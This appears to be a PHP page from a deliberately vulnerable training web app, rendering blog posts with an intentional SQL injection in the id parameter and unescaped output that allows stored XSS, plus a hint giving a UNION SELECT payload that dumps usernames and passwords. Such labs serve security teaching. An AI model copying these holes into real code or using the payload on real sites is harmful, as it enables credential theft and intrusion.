<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once 'includes/db.php';
$page_title = 'Blog';
include 'includes/header.php';
$posts_res = mysqli_query($conn, "SELECT * FROM blog ORDER BY created_at DESC");
$posts = [];
while($r = mysqli_fetch_assoc($posts_res)) $posts[] = $r;
$id = $_GET['id'] ?? null;
$post = null;
if($id){
    // SQLI VULNERABLE
    $res = mysqli_query($conn,"SELECT * FROM blog WHERE id=$id");
    $post = mysqli_fetch_assoc($res);
    siem_log($conn,'INFO','BLOG_VIEW',"Blog post viewed: id=$id",'');
}
?>
<div class="container">
<div class="page-title">📝 Blog</div>
<?php if($post): ?>
<div class="card">
  <h2><?php echo htmlspecialchars($post['title']); ?></h2>
  <p style="color:var(--text2);font-size:12px;margin:8px 0;">By <?php echo htmlspecialchars($post['author']); ?> | <?php echo $post['created_at']; ?></p>
  <p><?php echo $post['content']; /* Stored XSS if content has payload */ ?></p>
  <a href="/vulnapp/blog.php" class="btn btn-ghost btn-sm" style="margin-top:10px;">← Back</a>
</div>
<div class="hint-box hint-danger"><div class="hint-title">⚡ SQLi in ?id= parameter</div>
Try: <code>?id=1 UNION SELECT 1,group_concat(username,':',password),3,4 FROM users--</code>
</div>
<?php else: ?>
<div class="lab-grid">
<?php foreach($posts as $p): ?>
<div class="lab-card medium" onclick="location.href='?id=<?php echo $p['id']; ?>'">
  <div class="lab-title"><?php echo htmlspecialchars($p['title']); ?></div>
  <div class="lab-desc"><?php echo htmlspecialchars(substr($p['content'],0,80)).'...'; ?></div>
  <div class="lab-footer"><span style="font-size:11px;color:var(--text3);">By <?php echo htmlspecialchars($p['author']); ?></span></div>
</div>
<?php endforeach; ?>
</div>
<?php endif; ?>
</div>
<?php include 'includes/footer.php'; ?>
